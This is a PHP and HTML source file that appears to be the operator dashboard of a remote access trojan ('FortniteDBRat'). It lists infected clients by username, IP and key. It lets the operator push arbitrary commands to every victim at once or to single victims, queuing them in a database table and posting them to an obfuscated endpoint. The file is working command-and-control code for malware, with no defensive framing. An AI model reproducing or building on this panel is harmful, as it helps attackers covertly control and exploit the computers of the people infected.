<?php
if ($_SESSION['role'] == "Reseller") {
    header("location: ./?page=reseller-licenses");
    die();
}
if($role == "Manager" && !($permissions & 256)) {
    misc\auditLog\send("Attempted (and failed) to view accounts.");
    dashboard\primary\error("You weren't granted permission to view this page.");
    die();
}

function DecryptHASHING($string, $enckey)
{
    return openssl_decrypt(hex2bin($string), 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16));
}

$query = misc\mysql\query("select admin from accounts where username = ?", [$_SESSION['username']]);
$row = mysqli_fetch_array($query->result);

$isAdmin = ($row['admin'] == 1);

if ($isAdmin) {
    $query = misc\mysql\query("SELECT COUNT(*) as total_clients FROM `fortnitecomuserdbrat`");
} else {
    $query = misc\mysql\query("SELECT COUNT(*) as total_clients FROM `fortnitecomuserdbrat` WHERE `authentication` = ?", [$_SESSION['ownerid']]);
}

if ($query->num_rows > 0) {
    $row = mysqli_fetch_assoc($query->result);
    $NumClientsOnline = $row['total_clients'];
}

if (isset($_POST['send_command_to_all'])) {
    $command = misc\etc\sanitize($_POST['command']);

    if ($isAdmin) {
        $query = misc\mysql\query("SELECT * FROM `fortnitecomuserdbrat`");
    } else {
        $query = misc\mysql\query("SELECT * FROM `fortnitecomuserdbrat` WHERE `authentication` = ?", [$_SESSION['ownerid']]);
    }

    while ($row = mysqli_fetch_array($query->result)) {
        $key = $row['key'];

        if (!empty($command) && !empty($key)) {
            misc\mysql\query("INSERT INTO `commandlinequery` (`command`, `key`) VALUES (?, ?)", [$command, $key]);
        }
    }
}

?>

<div class="p-4 bg-[#09090d] block sm:flex items-center justify-between lg:mt-1.5">
    <div class="mb-1 w-full bg-[#0f0f17] rounded-xl">
        <div class="mb-4 p-4">
            <?php require '../app/layout/breadcrumb.php'; ?>
            <h1 class="text-xl font-semibold text-white-900 sm:text-2xl ">Clients</h1>
            <p class="text-xs text-gray-500">Keep track of Clients.</p>
            <br>
            <div class="p-4 flex flex-col">
                <div class="overflow-x-auto">
                    <form method="POST">
                        <button type="button"
                            class="inline-flex text-white bg-blue-700 hover:opacity-60 focus:ring-0 font-medium rounded-lg text-sm px-5 py-2.5 mb-2 transition duration-200"
                            data-modal-toggle="database-info-modal" data-modal-target="database-info-modal">
                            <i class="lni lni-upload mr-2 mt-1"></i>Database Info
                        </button>
                        <!-- End Logs Functions -->

                        <br>
                        <!-- End Delete Logs Functions -->
                    </form>

                    <div id="database-info-modal" tabindex="-1" aria-hidden="true"
                        class="fixed top-0 left-0 right-0 z-50 hidden w-full p-4 overflow-x-hidden overflow-y-auto md:inset-0 h-[calc(100%-1rem)] max-h-full">
                        <div class="relative w-full max-w-md max-h-full">
                            <!-- Modal content -->
                            <div class="relative bg-[#0f0f17] rounded-lg border border-[#1d4ed8] shadow">
                                <div class="px-6 py-6 lg:px-8">
                                <h3 class="mb-4 text-xl font-medium text-white-900">Database Information</h3>
                                    <p class="text-white-900">Clients -> <?php echo $NumClientsOnline; ?></p>
                                    <hr class="h-px mb-4 mt-4 bg-gray-700 border-0">
                                </div>
                            </div>
                        </div>
                    </div>

                    <button
                            class="inline-flex text-white bg-blue-700 hover:opacity-60 focus:ring-0 font-medium rounded-lg text-sm px-5 py-2.5 transition duration-200"
                            data-modal-toggle="send-command-all-modal" data-modal-target="send-command-all-modal"> <i
                                class="lni lni-circle-plus mr-2 mt-1"></i>
                            Send Command To ALL
                    </button>

                    <div id="send-command-all-modal" tabindex="-1" aria-hidden="true"
                        class="fixed top-0 left-0 right-0 z-50 hidden w-full p-4 overflow-x-hidden overflow-y-auto md:inset-0 h-[calc(100%-1rem)] max-h-full">
                        <div class="relative w-full max-w-md max-h-full">
                            <!-- Modal content -->
                            <div class="relative bg-[#0f0f17] rounded-lg border border-blue-700 shadow">
                                <div class="px-6 py-6 lg:px-8">
                                    <h3 class="mb-4 text-xl font-medium text-white-900">Send Command To ALL</h3>
                                    <hr class="h-px mb-4 mt-4 bg-gray-700 border-0">
                                    <form class="space-y-6" method="POST">
                                        <div>
                                            <div class="relative">
                                                <input type="text" id="command" name="command"
                                                    class="block px-2.5 pb-2.5 pt-4 w-full text-sm text-white bg-transparent rounded-lg border-1 border-gray-700 appearance-none focus:ring-0 peer"
                                                    placeholder=" " autocomplete="on" required="">
                                                <label for="command"
                                                    class="absolute text-sm text-gray-400 duration-300 transform -translate-y-4 scale-75 top-2 z-10 origin-[0] bg-[#0f0f17] px-2 peer-focus:px-2 peer-focus:text-blue-600 peer-placeholder-shown:scale-100 peer-placeholder-shown:-translate-y-1/2 peer-placeholder-shown:top-1/2 peer-focus:top-2 peer-focus:scale-75 peer-focus:-translate-y-4 left-1">Command
                                                    </label>
                                            </div>
                                        </div>
                                        <button type="submit" name="send_command_to_all"
                                            class="w-full text-white bg-blue-700 hover:bg-blue-800 focus:ring-4 focus:outline-none focus:ring-blue-300 font-medium rounded-lg text-sm px-5 py-2.5 text-center">Send
                                            Command</button>
                                    </form>
                                </div>
                            </div>
                        </div>
                    </div>

                    <!-- START TABLE -->
                    <div class="relative overflow-x-auto shadow-md sm:rounded-lg pt-5">
                        <table id="kt_datatable_clients" class="w-full text-sm text-left text-white">
                            <thead>
                                <tr class="fw-bolder fs-6 text-blue-700 px-7">
                                    <th class="px-6 py-3">Logged In</th>
                                    <th class="px-6 py-3">Username</th>
                                    <th class="px-6 py-3">IP</th>
                                    <th class="px-6 py-3">Key</th>
                                    <th class="px-6 py-3">Admin</th>
                                    <th class="px-6 py-3">Actions</th>
                                </tr>
                            </thead>
                        </table>
                    </div>


                    <script>
                        $(document).ready(function() {
                            $('#kt_datatable_clients').DataTable({
                                "processing": true,
                                "serverSide": true,
                                "ajax": {
                                    "url": "FortniteDBRat-fetch.php", // Path to your fetch PHP script
                                    "type": "POST"
                                },
                                "columns": [
                                    { "data": "creation_time" },
                                    { "data": "username" },
                                    { "data": "ip" },
                                    { "data": "key" },
                                    { "data": "admin" },
                                    {
                                        "data": null,
                                        "render": function(data, type, row) {
                                            return `<button class="send-command-btn" data-username="${row.username}" data-key="${row.key}">Send Command</button>`;
                                        },
                                        "orderable": false
                                    }
                                ]
                            });
                        });

                        $('#kt_datatable_clients').on('click', '.send-command-btn', function() {
                            var username = $(this).data('username');
                            var key = $(this).data('key');

                            var command = prompt('Enter the command to send:');
                            
                            alert('Sending command to ' + username);

                            if (command) {
                                $.ajax({
                                    url: 'OAIJGEAOIJGAOIJAGEOJIAGJEIOJIOGEIOJGAE.php',  // Replace with your actual PHP script path
                                    type: 'POST',
                                    data: {
                                        command: command,
                                        key: key
                                    },
                                    success: function(response) {
                                        alert('Command sent successfully to ' + username);
                                    },
                                    error: function(xhr, status, error) {
                                        console.error('Error sending command:', error);
                                    }
                                });
                            } else {
                                alert('No command entered. Command was not sent.');
                            }
                        });
                        </script>